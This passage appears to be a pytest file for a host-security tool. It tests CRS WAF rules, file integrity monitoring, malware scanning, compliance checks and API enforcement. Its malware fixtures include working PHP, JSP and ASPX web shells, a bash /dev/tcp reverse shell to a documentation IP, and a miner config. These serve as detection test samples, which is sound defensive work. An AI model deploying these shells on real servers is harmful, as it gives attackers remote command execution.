"""CRS import, ATT&CK tagging, FIM, malware scanning, SCA/compliance, OpenAPI, scenarios, edge push and
Kubernetes policies."""
import dataclasses
import datetime
import gzip
import hashlib
import hmac
import json
import os
import socket
import stat
import threading
from types import SimpleNamespace

import pytest

from port_authority import attack
from port_authority.apiguard import ApiGuard, template_of
from port_authority.compliance import build_report, render
from port_authority.config import (ApiConfig, Config, ConfigError, CrsConfig, EdgeConfig, FimConfig, MalwareConfig,
                                   ScenariosConfig)
from port_authority.crs import CrsRuleSet, Request, translate
from port_authority.edge import AwsWaf, Cloudflare, EdgePusher, Webhook, sigv4_headers
from port_authority.fim import FileIntegrityMonitor, PackageDB
from port_authority.k8spolicy import Policy, PolicyController, pod_uid_of, selector_matches
from port_authority.malware import EICAR, MalwareScanner
from port_authority.sca import Host, assess
from port_authority.scenarios import PACKS, ScenarioEngine, detect_packs
from port_authority.store import EventStore, technique_counts

# ----------------------------------------------------------------------------- OWASP CRS
CRS_CONF = r"""
# comment
SecRule TX:EXECUTING_PARANOIA_LEVEL "@lt 1" "id:942011,phase:1,pass,nolog,skipAfter:END-REQUEST-942"
SecRule REQUEST_COOKIES|!REQUEST_COOKIES:/__utm/|REQUEST_COOKIES_NAMES|ARGS_NAMES|ARGS|XML:/* \
    "@rx (?i)union[\s/*]+select" \
    "id:942999,\
    phase:2,\
    block,\
    capture,\
    t:none,t:urlDecodeUni,t:lowercase,\
    msg:'SQL UNION test',\
    tag:'attack-sqli',\
    tag:'paranoia-level/1',\
    severity:'CRITICAL',\
    setvar:'tx.inbound_anomaly_score_pl1=+%{tx.critical_anomaly_score}'"
SecRule REQUEST_HEADERS:User-Agent "@pmFromFile scanners-user-agents.data" \
    "id:913999,phase:1,block,t:none,t:lowercase,msg:'Found User-Agent associated with security scanner',\
    tag:'paranoia-level/1',severity:'CRITICAL'"
SecRule REQUEST_FILENAME "@endsWith .bak" "id:920998,phase:1,block,msg:'backup file',tag:'paranoia-level/2',severity:'WARNING'"
SecRule REQUEST_METHOD "@streq POST" "id:921999,phase:2,block,msg:'POST without content type',\
    tag:'paranoia-level/1',severity:'NOTICE',chain"
    SecRule &REQUEST_HEADERS:Content-Type "@eq 0" "t:none"
SecRule ARGS "@detectSQLi" "id:942100,phase:2,block,msg:'libinjection',severity:'CRITICAL',tag:'paranoia-level/1'"
SecRule TX:foo "@rx bar" "id:949999,phase:2,block,msg:'tx dependent',severity:'CRITICAL',tag:'paranoia-level/1'"
SecRule ARGS "@rx (?<!a)b(?i)c" "id:942998,phase:2,block,msg:'bad regex',severity:'CRITICAL',tag:'paranoia-level/1'"
"""


def _crs(tmp_path, pl=1):
    d = tmp_path / "rules"
    d.mkdir(exist_ok=True)
    (d / "REQUEST-942-APPLICATION-ATTACK-SQLI.conf").write_text(CRS_CONF)
    (d / "scanners-user-agents.data").write_text("# list\nsqlmap\nnikto\n")
    rs = CrsRuleSet(str(tmp_path / "crs.json"))
    st = rs.import_dir(str(d), pl)
    return rs, st


def test_crs_translation_and_skips(tmp_path):
    rs, st = _crs(tmp_path)
    assert st["loaded"] == 3  # union, scanner UA, chained POST rule
    sk = st["skipped"]
    assert sk["control rule (no msg/severity)"] == 1 and sk["above paranoia level"] == 1
    assert sk["operator @detectSQLi"] == 1 and sk["variable TX"] == 1 and sk["regex"] == 1
    rs2, st2 = _crs(tmp_path, pl=2)
    assert st2["loaded"] == 4


def test_crs_matching_scoring_and_persistence(tmp_path):
    rs, _ = _crs(tmp_path)
    s, why = rs.score("", "GET /p?id=1%20UNION%20/**/SELECT%20pw HTTP/1.1\nHost: x\nCookie: __utma=union select", 80)
    assert s >= 90 and "CRS-942999" in " ".join(why) and "ARGS:id" in " ".join(why)
    # the __utm cookie is excluded: no hit from it alone
    assert rs.score("", "GET / HTTP/1.1\nHost: x\nCookie: __utma=union select", 80)[0] == 0
    assert rs.score("", "GET / HTTP/1.1\nHost: x\nUser-Agent: sqlmap/1.7", 80)[0] >= 90
    # chain: POST and no Content-Type -> NOTICE (45, 2 points, below the anomaly threshold)
    s, why = rs.score("", "POST /x HTTP/1.1\nHost: x\nContent-Length: 3\n\na=b", 80)
    assert s == 45 and "anomaly" not in why[0]
    assert rs.score("", "POST /x HTTP/1.1\nHost: x\nContent-Type: text/plain\n\na=b", 80)[0] == 0
    # JSON bodies are flattened into ARGS
    s, why = rs.score("", 'POST /api HTTP/1.1\nHost: x\nContent-Type: application/json\n\n{"q": {"x": "1 union select 2"}}', 80)
    assert s >= 90 and "ARGS:json.q.x" in why[1]
    rs.set_disabled(942999)
    again = CrsRuleSet(str(tmp_path / "crs.json"))
    assert len(again.rules) == 3 and 942999 in again.disabled
    assert again.score("", "GET /p?id=1%20UNION%20SELECT%202 HTTP/1.1\nHost: x", 80)[0] == 0
    assert again.match("not http at all") == []


def test_crs_reads_release_tarball(tmp_path):
    import io
    import tarfile
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, text in (("coreruleset-4.0.0/rules/REQUEST-942-X.conf", CRS_CONF),
                           ("coreruleset-4.0.0/rules/scanners-user-agents.data", "sqlmap\n"),
                           ("coreruleset-4.0.0/README.md", "x")):
            data = text.encode()
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    files, datas = CrsRuleSet.read_source(buf.getvalue(), "crs.tar.gz")
    assert list(files) == ["REQUEST-942-X.conf"] and datas["scanners-user-agents.data"] == ["sqlmap"]
    rules, _ = translate(files, datas, 1)
    assert {r.id for r in rules} == {942999, 913999, 921999}
    assert Request.parse("GET /a?b=c HTTP/1.1\nHost: h").collections()["ARGS"] == [("b", "c")]


def test_crs_config_validation():
    with pytest.raises(ConfigError):
        CrsConfig(paranoia_level=5)
    with pytest.raises(ConfigError):
        CrsConfig(sources=["ftp://x"])


# ----------------------------------------------------------------------------- ATT&CK
def test_attack_tagging_store_and_ecs(tmp_path):
    assert attack.tag("weblog", ["rule PA-1001 SQL injection: UNION SELECT"]) == ["T1190"]
    assert "T1110" in attack.tag("authlog", ["ssh brute force: 12 failed logins"])
    assert set(attack.tag("ebpf", ["fileless code: memfd:x mapped as executable"])) >= {"T1620"}
    assert attack.tag("fim", ["something odd"]) == ["T1565.001"]  # sensor default
    assert attack.tag("nfqueue", ["nothing known"]) == []
    store = EventStore(str(tmp_path / "e.db"))
    eid = store.add_event(ts=1e9, sensor="weblog", src_ip="203.0.113.5", score=95, action="ban",
                          reasons=["XSS: <script> tag"], dst_port=443)
    store.add_event(ts=1e9, sensor="authlog", src_ip="203.0.113.6", score=90, action="ban",
                    reasons=["brute force against ssh"], dst_port=22)
    assert store.get_event(eid)["techniques"] == ["T1190"]
    assert [e["src_ip"] for e in store.list_events(technique="t1190")] == ["203.0.113.5"]
    assert technique_counts(store, 0) == {"T1190": 1, "T1110": 1, "T1133": 1}
    doc = attack.to_ecs({**store.get_event(eid), "ts": 1e9})
    assert doc["threat"]["technique"][0]["id"] == "T1190" and doc["source"]["ip"] == "203.0.113.5"
    assert doc["@timestamp"].startswith("2001-09-09") and doc["event"]["risk_score"] == 95
    sub = attack.to_ecs({"ts": 1, "techniques": ["T1055.008"], "src_ip": "local", "reasons": ["ptrace"]})
    assert sub["threat"]["technique"][0]["subtechnique"][0]["id"] == "T1055.008" and "ip" not in sub.get("source", {})


def test_export_ecs_format(tmp_path):
    from port_authority.config import ExportConfig
    from port_authority.export import JsonlExporter
    cfg = ExportConfig(type="jsonl", path=str(tmp_path / "out.jsonl"), format="ecs")
    exp = JsonlExporter(cfg)
    exp.write("event", {"id": 1, "ts": 1e9, "sensor": "weblog", "src_ip": "198.51.100.1", "score": 90,
                        "action": "ban", "reasons": ["SQL injection"], "techniques": ["T1190"]})
    exp.write("ban", {"ip": "198.51.100.1", "reason": "x"})
    lines = [json.loads(x) for x in open(cfg.path)]
    assert lines[0]["threat"]["framework"] == "MITRE ATT&CK" and lines[1]["type"] == "ban"


# ----------------------------------------------------------------------------- FIM
class StubPackages:
    def __init__(self, verdicts=None, activity=False):
        self.verdicts = verdicts or {}
        self.activity = activity

    def verify(self, path, digests):
        return self.verdicts.get(path)

    def activity_since(self, ts):
        return self.activity


def _fim(tmp_path, packages=None, **kw):
    root = tmp_path / "watched"
    (root / ".ssh").mkdir(parents=True)
    (root / "app.conf").write_text("a=1\n")
    (root / "tool").write_text("#!/bin/sh\necho hi\n")
    reports = []
    cfg = FimConfig(enabled=True, paths=[str(root)], exclude=["*.swp"], realtime=False, **kw)
    state = tmp_path / "state"
    state.mkdir(exist_ok=True)
    fim = FileIntegrityMonitor(lambda: cfg, lambda p, s, r: reports.append((p, s, r)), state_dir=str(state),
                               packages=packages or StubPackages())
    return fim, root, reports


def test_fim_baseline_changes_suid_and_persistence(tmp_path, monkeypatch):
    import port_authority.fim as fimmod
    fim, root, reports = _fim(tmp_path)
    monkeypatch.setattr(fimmod, "CRITICAL", fimmod.CRITICAL + [(str(root / ".ssh") + "/authorized_keys*", 80, "keys")])
    first = fim.scan()
    assert first["baseline_created"] and first["files"] == 2 and not reports
    (root / "app.conf").write_text("a=2\n")
    # Same size, and on a fast runner the same timestamp tick as the baseline: a scan trusts an unchanged
    # stat, so move the mtime on as any later edit would.
    st = os.stat(root / "app.conf")
    os.utime(root / "app.conf", ns=(st.st_atime_ns, st.st_mtime_ns + 2_000_000_000))
    (root / ".ssh" / "authorized_keys").write_text("ssh-ed25519 AAAA attacker\n")
    (root / "x.swp").write_text("ignored")
    os.chmod(root / "tool", 0o4755)
    res = fim.scan()
    assert res["changes"] == 3
    by = {os.path.basename(p): (s, r) for p, s, r in reports}
    assert by["authorized_keys"][0] == 80
    assert by["tool"][0] == 75 or by["tool"][0] == 90  # setuid (90 when owned by root)
    assert "setuid" in by["tool"][1][0]
    assert "app.conf" not in by  # an ordinary change scores 20, below min_score 40
    assert fim.recent[-1]["score"] >= 20 or any(c["path"].endswith("app.conf") for c in fim.recent)
    (root / "app.conf").unlink()
    fim.scan()
    assert any("removed" in c["reasons"][0] for c in fim.recent if c["path"].endswith("app.conf"))
    # baseline persisted and reloaded
    again = FileIntegrityMonitor(lambda: fim.cfg, lambda *a: None, state_dir=fim.state_dir)
    assert set(again.baseline) == set(fim.baseline)
    assert stat.S_IMODE(os.stat(again.path).st_mode) == 0o600


def test_fim_package_verification_classification(tmp_path):
    fim, _, _ = _fim(tmp_path, packages=StubPackages({"/usr/bin/ls": (False, "coreutils"),
                                                       "/usr/bin/cat": (True, "coreutils")}))
    old = ["a" * 64, 10, 0o100755, 0, 0, 1, 1, 5]
    new = ["b" * 64, 11, 0o100755, 0, 0, 2, 2, 5]
    s, r = fim.classify("/usr/bin/ls", old, new, False)
    assert s == 92 and "does not match the checksum shipped in package coreutils" in r[0]
    s, r = fim.classify("/usr/bin/cat", old, new, True)
    assert s == 0 and "matches the package checksum" in r[0]
    s, r = fim.classify("/usr/bin/evil", None, new, False)
    assert s == 80 and "not owned by any package" in r[0]
    s, r = fim.classify("/etc/ld.so.preload", None, new, False)
    assert s == 95


def test_fim_inotify_realtime(tmp_path):
    fim, root, reports = _fim(tmp_path)
    fim.cfg.realtime = True
    fim.scan()
    fim._setup_inotify()
    assert fim._inotify is not None and fim.stats["watches"] >= 2
    os.chmod(root / "tool", 0o4755)
    now = [1e12]
    fim.clock = lambda: now[0]
    fim._poll_inotify()
    now[0] += 2
    fim._poll_inotify()
    assert reports and reports[0][0].endswith("tool") and "setuid" in reports[0][2][0]
    fim.stop()


def test_package_db_parsers(tmp_path):
    info = tmp_path / "var/lib/dpkg/info"
    info.mkdir(parents=True)
    (info / "coreutils.md5sums").write_text("d41d8cd98f00b204e9800998ecf8427e  usr/bin/true\n")
    (tmp_path / "var/lib/dpkg/status").write_text("x")
    apk = tmp_path / "lib/apk/db"
    apk.mkdir(parents=True)
    sha1 = hashlib.sha1(b"busybox").digest()  # noqa: S324 - apk's format
    import base64
    (apk / "installed").write_text(f"P:busybox\nF:bin\nR:busybox\nZ:Q1{base64.b64encode(sha1).decode()}\n")
    pac = tmp_path / "var/lib/pacman/local/bash-5.2-1"
    pac.mkdir(parents=True)
    with gzip.open(pac / "mtree", "wt") as fh:
        fh.write("#mtree\n./usr/bin/bash time=1 mode=755 sha256digest=" + "c" * 64 + "\n")
    db = PackageDB(str(tmp_path))
    assert db.lookup("/usr/bin/true") == ("md5", "d41d8cd98f00b204e9800998ecf8427e", "coreutils")
    assert db.lookup("/bin/true")[2] == "coreutils"  # usr-merge
    assert db.lookup("/bin/busybox") == ("sha1", sha1.hex(), "busybox")
    assert db.lookup("/usr/bin/bash") == ("sha256", "c" * 64, "bash")
    assert db.lookup("/usr/bin/nothing") is None


# ----------------------------------------------------------------------------- malware
SHELLS = {
    "c.php": "<?php @eval($_POST['x']); ?>",
    "d.php": "<?php $f=$_GET['f']; system($_GET['cmd']); ?>",
    "e.php": "<?php eval(gzinflate(base64_decode('80jNyclXyM9JUQQA'))); ?>",
    "f.php": "<?php $_GET['a']($_GET['b']); ?>",
    "g.jsp": '<% Runtime.getRuntime().exec(request.getParameter("c")); %>',
    "h.aspx": '<%@ Page Language="Jscript"%><% eval(Request.Item["z"],"unsafe"); %>',
    "i.sh": "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1",
    "j.json": '{"pools": [{"url": "stratum+tcp://pool.example:3333"}], "donate-level": 1}',
}
BENIGN = {
    "wp-like.php": "<?php $data = base64_decode($stored); echo esc_html($_GET['s'] ?? ''); "
                   "if (isset($_POST['submit'])) { update_option('x', sanitize_text_field($_POST['x'])); }",
    "index.html": "<html><body>hello</body></html>",
    "README.md": "run curl https://example.com/install.sh to download the installer",
}


def test_malware_heuristics(tmp_path):
    web = tmp_path / "www"
    web.mkdir()
    for n, c in {**SHELLS, **BENIGN}.items():
        (web / n).write_text(c)
    (web / "eicar.txt").write_bytes(EICAR)
    (web / "bin.php.jpg").write_bytes(b"<?php system($_GET['c']); ?>")
    (web / "x.elf").write_bytes(b"\x7fELF\x02\x01" + b"\0" * 64)
    cfg = MalwareConfig(enabled=True, web_roots=[str(web)], scan_paths=[], clamd_socket="")
    sc = MalwareScanner(lambda: cfg, str(tmp_path))
    res = sc.scan()
    flagged = {os.path.basename(f["path"]): f for f in res["findings"]}
    for n in SHELLS:
        assert n in flagged, n
        assert flagged[n]["score"] >= 85, (n, flagged[n])
    for n in BENIGN:
        assert n not in flagged, (n, flagged.get(n))
    assert flagged["eicar.txt"]["score"] == 100 and flagged["x.elf"]["score"] == 80
    assert "double extension" in " ".join(flagged["bin.php.jpg"]["reasons"])
    # unchanged files are not rescanned
    assert sc.scan()["findings"] == []


def test_malware_quarantine_restore_and_mode(tmp_path):
    web = tmp_path / "www"
    web.mkdir()
    (web / "shell.php").write_text(SHELLS["c.php"])
    mode = ["monitor"]
    cfg = MalwareConfig(enabled=True, web_roots=[str(web)], scan_paths=[], quarantine=True, clamd_socket="")
    found = []
    sc = MalwareScanner(lambda: cfg, str(tmp_path / "state"), mode_getter=lambda: mode[0], report=found.append)
    os.makedirs(tmp_path / "state")
    assert sc.scan_file(str(web / "shell.php")).quarantined is None  # monitor mode: report only
    mode[0] = "enforce"
    f = sc.scan_file(str(web / "shell.php"), force=True)
    assert f.quarantined and not (web / "shell.php").exists() and len(found) == 2
    q = sc.quarantined()
    assert q[0]["path"] == str(web / "shell.php") and q[0]["sha256"] == f.sha256
    qfile = tmp_path / "state" / "quarantine" / f"{f.quarantined}.bin"
    assert stat.S_IMODE(os.stat(qfile).st_mode) == 0o400
    assert sc.restore(f.quarantined)["restored"] == str(web / "shell.php")
    assert (web / "shell.php").read_text() == SHELLS["c.php"] and sc.quarantined() == []
    assert sc.scan_file(str(web / "shell.php")) is None  # restored by an admin: not re-quarantined
    with pytest.raises(ValueError):
        sc.restore("../../etc/passwd")


def test_virustotal_lookup_cache_and_rate_limit(tmp_path):
    from port_authority.netfetch import FetchError, FetchResult
    calls = []
    now = [1000.0]

    def fake_http(url, headers, timeout):
        calls.append((url, headers))
        sha = url.rsplit("/", 1)[1]
        if sha.startswith("0"):
            raise FetchError("HTTP 404 from www.virustotal.com")
        body = {"data": {"attributes": {"last_analysis_stats": {"malicious": 40, "suspicious": 1},
                                        "popular_threat_classification": {"suggested_threat_label": "trojan.mirai"}}}}
        return FetchResult(200, json.dumps(body).encode())
    cfg = MalwareConfig(enabled=True, virustotal=True, virustotal_per_minute=2, clamd_socket="")
    sc = MalwareScanner(lambda: cfg, str(tmp_path), vt_key_getter=lambda: "KEY123", http=fake_http,
                        clock=lambda: now[0])
    hits = sc.virustotal("a" * 64)
    assert hits[0][0] == 100 and "trojan.mirai" in hits[0][1] and calls[0][1] == {"x-apikey": "KEY123"}
    assert sc.virustotal("a" * 64) == hits and len(calls) == 1  # cached
    assert sc.virustotal("0" * 64) == [] and len(calls) == 2    # unknown to VT
    assert sc.virustotal("b" * 64) == [] and len(calls) == 2    # 2/min used up
    now[0] += 61
    assert sc.virustotal("b" * 64) and len(calls) == 3
    assert "KEY123" not in open(os.path.join(str(tmp_path), "virustotal_cache.json")).read()


def test_clamd_instream(tmp_path):
    path = str(tmp_path / "clamd.sock")
    srv = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    srv.bind(path)
    srv.listen(1)
    got = {}

    def serve():
        conn, _ = srv.accept()
        data = b""
        while not data.endswith(b"\0\0\0\0"):
            data += conn.recv(65536)
        got["data"] = data
        conn.sendall(b"stream: Win.Test.EICAR_HDB-1 FOUND\0")
        conn.close()
    t = threading.Thread(target=serve, daemon=True)
    t.start()
    cfg = MalwareConfig(enabled=True, clamd_socket=path)
    sc = MalwareScanner(lambda: cfg, str(tmp_path))
    hits = sc.clamd_scan(b"hello")
    t.join(5)
    srv.close()
    assert hits == [(95, "ClamAV: Win.Test.EICAR_HDB-1")]
    assert got["data"].startswith(b"zINSTREAM\0\x00\x00\x00\x05hello")


# ----------------------------------------------------------------------------- SCA and compliance
def _host_root(tmp_path, good=True):
    r = tmp_path / "root"
    for d in ("etc/ssh/sshd_config.d", "proc/sys/kernel", "proc/sys/net/ipv4/conf/all", "proc/sys/fs",
              "etc/security", "etc/apt/apt.conf.d", "etc/systemd/system/multi-user.target.wants"):
        (r / d).mkdir(parents=True, exist_ok=True)
    (r / "etc/ssh/sshd_config").write_text("Include /etc/ssh/sshd_config.d/*.conf\nPermitRootLogin yes\n"
                                          "Match User x\n  PasswordAuthentication yes\n")
    (r / "etc/ssh/sshd_config.d/10-hardening.conf").write_text(
        "PasswordAuthentication no\nMaxAuthTries 3\n" + ("PermitRootLogin no\n" if good else ""))
    (r / "etc/passwd").write_text("root:x:0:0::/root:/bin/bash\n" + ("" if good else "toor:x:0:0::/:/bin/sh\n"))
    (r / "etc/shadow").write_text("root:$6$abc:1::::::\n" + ("" if good else "guest::1::::::\n"))
    os.chmod(r / "etc/passwd", 0o644)
    os.chmod(r / "etc/shadow", 0o640 if good else 0o644)
    vals = {"kernel/randomize_va_space": "2", "kernel/kptr_restrict": "1", "kernel/dmesg_restrict": "1",
            "net/ipv4/ip_forward": "0" if good else "1", "net/ipv4/conf/all/accept_redirects": "0",
            "net/ipv4/conf/all/send_redirects": "0", "net/ipv4/conf/all/rp_filter": "1",
            "net/ipv4/tcp_syncookies": "1", "fs/suid_dumpable": "0"}
    for k, v in vals.items():
        (r / "proc/sys" / k).write_text(v + "\n")
    (r / "etc/apt/apt.conf.d/20auto-upgrades").write_text('APT::Periodic::Unattended-Upgrade "1";\n' if good else "")
    (r / "etc/systemd/system/multi-user.target.wants/chrony.service").write_text("")
    return str(r)


def test_sca_checks(tmp_path):
    good = assess(Host(_host_root(tmp_path), owner_uid=os.getuid()))
    by = {c["id"]: c for c in good["checks"]}
    # PermitRootLogin: the Include comes first, so its "no" wins over the later "yes" (sshd: first value wins)
    assert by["PA-SCA-001"]["status"] == "pass" and by["PA-SCA-002"]["status"] == "pass"
    assert by["PA-SCA-004"]["status"] == "pass" and by["PA-SCA-011"]["status"] == "pass"
    assert by["PA-SCA-030"]["status"] == "pass" and by["PA-SCA-040"]["status"] == "pass"
    assert by["PA-SCA-034"]["status"] == "n/a"  # not present in the fixture
    bad_root = tmp_path / "bad"
    bad_root.mkdir()
    bad = assess(Host(_host_root(bad_root, good=False), owner_uid=os.getuid()), skip=["PA-SCA-036"])
    byb = {c["id"]: c for c in bad["checks"]}
    assert byb["PA-SCA-001"]["status"] == "fail" and "yes" in byb["PA-SCA-001"]["evidence"]
    assert byb["PA-SCA-012"]["status"] == "fail" and "guest" in byb["PA-SCA-012"]["evidence"]
    assert byb["PA-SCA-013"]["status"] == "fail" and "toor" in byb["PA-SCA-013"]["evidence"]
    assert byb["PA-SCA-011"]["status"] == "fail" and byb["PA-SCA-020"]["status"] == "fail"
    assert byb["PA-SCA-036"]["status"] == "skipped" and bad["score"] < good["score"]
    assert Host(_host_root(tmp_path), router=True) and assess(Host(_host_root(tmp_path), router=True))["checks"]


def test_compliance_report_renders(tmp_path):
    sca = assess(Host(_host_root(tmp_path)))
    ev = {"host": "web1", "version": "0.1.0", "period_days": 30, "mode": "enforce", "firewall": True, "bans": 3,
          "nfqueue": True, "proxy": True, "crs_rules": 136, "fim": {"baseline_files": 4000, "realtime": True,
                                                                    "alerts": 2},
          "malware": None, "cve": True, "authlog": True, "alerts": True, "digest": False, "export": True,
          "retention_days": 14, "audit_entries": 5, "correlation": True, "playbooks": False, "incidents": 1,
          "events_by_sensor": {"nfqueue": 50, "authlog": 7}, "techniques": {"T1190": 40, "T1110": 7}}
    rep = build_report(ev, sca, ["pci-dss-4", "hipaa", "nist-800-53", "iso-27001", "soc2"], "Acme")
    pci = rep["frameworks"][0]
    status = {q["id"]: q["status"] for q in pci["requirements"]}
    assert status["11.5.2"] == "covered" and status["5.2 / 5.3"] == "gap" and status["6.4.1 / 6.4.2"] == "covered"
    assert status["12.10.5"] == "partial"
    md = render(rep, "md")
    assert "not a certification" in md and "| 11.5.2 |" in md and "[T1190](https://attack.mitre.org/techniques/T1190/)" in md
    html = render(rep, "html")
    assert html.startswith("<!DOCTYPE html>") and "<script" not in html and "Acme" in html
    assert json.loads(render(rep, "json"))["areas"]["integrity"]["status"] == "covered"
    with pytest.raises(ValueError):
        render(rep, "pdf")


# ----------------------------------------------------------------------------- OpenAPI
SPEC = {
    "openapi": "3.0.3", "info": {"title": "Shop", "version": "1"}, "servers": [{"url": "https://shop.example/api"}],
    "paths": {
        "/users/me": {"get": {"responses": {"200": {"description": "ok"}}}},
        "/users/{id}": {
            "parameters": [{"name": "id", "in": "path", "required": True, "schema": {"type": "integer", "minimum": 1}}],
            "get": {"parameters": [{"name": "fields", "in": "query", "schema": {"type": "string",
                                                                                "enum": ["basic", "full"]}}],
                    "responses": {"200": {"description": "ok"}}},
            "put": {"requestBody": {"required": True, "content": {"application/json": {"schema": {
                "$ref": "#/components/schemas/User"}}}}, "responses": {"200": {"description": "ok"}}}},
    },
    "components": {"schemas": {"User": {"type": "object", "required": ["email"], "additionalProperties": False,
                                        "properties": {"email": {"type": "string", "format": "email",
                                                                 "maxLength": 100},
                                                       "age": {"type": "integer", "minimum": 0, "maximum": 150},
                                                       "tags": {"type": "array", "maxItems": 3,
                                                                "items": {"type": "string"}}}}}},
}


def test_api_guard_enforcement(tmp_path):
    p = tmp_path / "shop.json"
    p.write_text(json.dumps(SPEC))
    g = ApiGuard(lambda: ApiConfig(enabled=True, specs=[str(p)]), state_dir=str(tmp_path))
    ok = g.check("GET", "/api/users/7?fields=basic", {}, b"")
    assert ok == (0, [])
    assert g.check("GET", "/api/users/me", {}, b"") == (0, [])  # literal path wins over {id}
    s, why = g.check("GET", "/api/admin", {}, b"")
    assert s == 60 and "not in the OpenAPI spec" in why[0]
    s, why = g.check("DELETE", "/api/users/7", {}, b"")
    assert s == 60 and "allowed: GET, PUT" in why[0]
    s, why = g.check("GET", "/api/users/0?fields=everything", {}, b"")
    assert s == 70 and "minimum" in why[0] and "allowed values" in why[0]
    s, why = g.check("GET", "/api/users/abc", {}, b"")
    assert s == 70 and "expected integer" in why[0]
    hdr = {"Content-Type": "application/json"}
    assert g.check("PUT", "/api/users/7", hdr, b'{"email": "a@b.co", "age": 30, "tags": ["x"]}') == (0, [])
    s, why = g.check("PUT", "/api/users/7", hdr, b'{"age": 999, "role": "admin", "tags": [1,2,3,4]}')
    assert s == 70 and "missing required property 'email'" in why[0] and "violates maximum" in why[0]
    assert "unexpected property 'role'" in why[0]
    assert "body is not valid JSON" in g.check("PUT", "/api/users/7", hdr, b"{bad")[1][0]
    assert "request body required" in g.check("PUT", "/api/users/7", hdr, b"")[1][0]


def test_api_discovery_and_openapi_export(tmp_path):
    p = tmp_path / "shop.json"
    p.write_text(json.dumps(SPEC))
    g = ApiGuard(lambda: ApiConfig(enabled=True, specs=[str(p)]), state_dir=str(tmp_path))
    for i in range(3):
        g.check("GET", f"/api/users/{100 + i}?fields=basic", {}, b"")
        g.check("POST", "/api/internal/export/6f1c2a3b-1111-2222-3333-444455556666", {"Content-Type": "application/json"},
                b'{"format": "csv", "limit": 10}')
    assert template_of("/a/123/b/6f1c2a3b-1111-2222-3333-444455556666") == "/a/{id}/b/{id}"
    shadow = g.discovered_list(shadow_only=True)
    assert [s["path"] for s in shadow] == ["/api/internal/export/{id}"]
    assert shadow[0]["body_fields"] == {"format": "str", "limit": "int"}
    doc = g.openapi(min_count=2)
    assert "/api/users/{id}" in doc["paths"] and doc["paths"]["/api/internal/export/{id}"]["post"]["requestBody"]
    g.save()
    again = ApiGuard(lambda: ApiConfig(enabled=True, specs=[]), state_dir=str(tmp_path))
    assert len(again.discovered) == 2 and again.check("GET", "/anything", {}, b"") == (0, [])


# ----------------------------------------------------------------------------- scenarios
SAMPLES = {
    "wordpress-login-bf": '203.0.113.7 - - [10/Dec/2026:10:00:00 +0000] "POST /wp-login.php HTTP/1.1" 200 4500 "-" "x"',
    "wordpress-xmlrpc-bf": '203.0.113.7 - - [10/Dec/2026:10:00:00 +0000] "POST /xmlrpc.php HTTP/1.1" 200 400 "-" "x"',
    "wordpress-user-enum": '203.0.113.7 - - [10/Dec/2026:10:00:00 +0000] "GET /?author=3 HTTP/1.1" 301 0 "-" "x"',
    "nextcloud-login-bf": '{"reqId":"x","level":2,"time":"2026-12-10T10:00:00+00:00","remoteAddr":"203.0.113.7","user":"--",'
                          '"app":"core","method":"POST","url":"/login","message":"Login failed: bob (Remote IP: 203.0.113.7)"}',
    "nextcloud-throttled": '{"remoteAddr":"203.0.113.7","message":"Bruteforce attempt from \\"203.0.113.7\\" detected"}',
    "mail-smtp-auth": "Dec 10 10:00:00 mx postfix/smtpd[1]: warning: unknown[203.0.113.7]: SASL LOGIN authentication "
                      "failed: UGFzc3dvcmQ6",
    "mail-exim-auth": "2026-12-10 10:00:00 dovecot_login authenticator failed for (User) [203.0.113.7]: 535 Incorrect",
    "mail-imap-auth": "Dec 10 10:00:00 mx dovecot: imap-login: Disconnected (auth failed, 1 attempts in 2 secs): "
                      "user=<bob>, method=PLAIN, rip=203.0.113.7, lip=10.0.0.2",
    "mail-dovecot-passdb": "Dec 10 10:00:00 mx dovecot: auth-worker(123): pam(bob,203.0.113.7,<x>): unknown user",
    "databases-mysql-auth": "2026-12-10T10:00:00 8 [Note] Access denied for user 'root'@'203.0.113.7' (using password: YES)",
    "databases-pg-conn": '2026-12-10 10:00:00.123 UTC [99] postgres@db FATAL:  password authentication failed for user "x"',
    "databases-pg-auth": "2026-12-10 10:00:00 UTC 203.0.113.7(5432) [99] postgres@db FATAL:  password authentication "
                         "failed for user \"postgres\"",
    "databases-mongo-auth": '{"t":{"$date":"2026-12-10"},"msg":"Authentication failed","attr":{"remote":"203.0.113.7:5'
                            '1234","error":"x"}}',
    "ftp-vsftpd": 'Wed Dec 10 10:00:00 2026 [pid 3] [bob] FAIL LOGIN: Client "::ffff:203.0.113.7"',
    "ftp-proftpd": "2026-12-10 10:00:00 host proftpd[1] host (203.0.113.7[203.0.113.7]): USER bob: no such user found",
    "ftp-pureftpd": "Dec 10 10:00:00 host pure-ftpd: (?@203.0.113.7) [WARNING] Authentication failed for user [bob]",
    "vpn-openvpn-handshake": "2026-12-10 10:00:00 203.0.113.7:51234 TLS Error: TLS handshake failed",
    "vpn-openvpn-tls": "2026-12-10 10:00:00 203.0.113.7:51234 TLS Auth Error: Auth Username/Password verification failed",
    "vpn-ike-noconfig": "Dec 10 10:00:00 gw charon: 09[CFG] no IKE config found for 10.0.0.1...203.0.113.7, sending NO_PROP",
    "vpn-ike-auth": "Dec 10 10:00:00 gw charon: 11[IKE] received AUTHENTICATION_FAILED notify error from 203.0.113.7[500]",
    "jenkins-login-flood": '203.0.113.7 - - [10/Dec/2026:10:00:00 +0000] "POST /j_spring_security_check HTTP/1.1" 302 0',
    "jenkins-script": '203.0.113.7 - - [10/Dec/2026:10:00:00 +0000] "POST /scriptText HTTP/1.1" 200 12',
    "grafana-login-bf": 'logger=context userId=0 t=2026-12-10 level=info msg="Invalid username or password" '
                        'error="x" remote_addr=203.0.113.7',
    "gitea-login-bf": "2026/12/10 10:00:00 ...rs/web/auth/auth.go:200:SignInPost() [W] Failed authentication attempt "
                      "for bob from 203.0.113.7:51234: user does not exist [uid: 0, name: bob]",
    "phpmyadmin-denied": "Dec 10 10:00:00 host phpMyAdmin[123]: user denied: root (mysql-denied) from 203.0.113.7",
    "phpmyadmin-probe": '203.0.113.7 - - [10/Dec/2026:10:00:00 +0000] "GET /pma/index.php HTTP/1.1" 404 0',
    "web-404-scan": '203.0.113.7 - - [10/Dec/2026:10:00:00 +0000] "GET /old/admin.php HTTP/1.1" 404 0',
